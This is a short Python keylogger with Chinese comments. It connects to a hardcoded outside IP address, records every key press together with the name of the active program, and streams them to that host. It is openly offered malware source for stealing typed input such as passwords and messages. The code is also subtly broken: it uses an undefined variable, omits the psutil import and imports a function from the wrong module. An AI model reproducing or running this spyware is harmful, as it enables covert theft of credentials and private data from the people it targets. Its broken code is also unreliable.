from socket import*
import keyboard
from win32gui import*           #pip install pywin32,psutil
s = socket()
s.connect(("146.56.223.48", 8888))
last_pname=''
def on_press_key(event):             #检测按键干啥
    global last_pname
    wnd = GetForegroundWindow()       #获取当前的活动窗口id
    _, pid = GetWindowThreadProcessId(wnd)      #通过窗口ID去获取进程id
    pname = psutil.Process(pid).name()                #通过进程id获取进程名称
    if pname!=last_name:
        s.send(f"\n正在操作【{pname}】:".encode())
        last_pname=pname


    if len(event.name)==1:
        s.send(event.name.encode())
    else:
        s.send(f'[{event.name}]'.encode())
keyboard.on_press(on_press_key)
keyboard.wait()
